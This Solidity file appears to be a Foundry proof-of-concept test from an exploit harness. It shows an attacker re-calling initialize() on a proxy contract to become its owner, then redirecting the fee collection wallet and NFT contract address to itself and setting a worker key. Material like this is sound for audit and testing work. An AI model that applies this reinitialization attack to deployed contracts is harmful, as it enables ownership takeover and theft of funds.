// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9009_L11_r2 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xA11CE);
        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes memory data = abi.encodeWithSignature("initialize()");
        bool ok = _bypass("reinitializeProxy", address(blueprint), data);
        assertTrue(ok, "initialize bypass failed");

        // If we reach here, attacker is owner
        vm.prank(attacker);
        assertEq(blueprint.owner(), attacker, "attacker not owner");

        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);
        assertEq(blueprint.feeCollectionWalletAddress(), attacker, "fee wallet not set");

        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");
        assertEq(blueprint.getWorkerPublicKey(attacker), hex"1234", "worker key not set");

        vm.prank(attacker);
        blueprint.setNFTContractAddress(attacker);
        assertEq(blueprint.nftContractAddress(), attacker, "nft contract not set");
    }
}
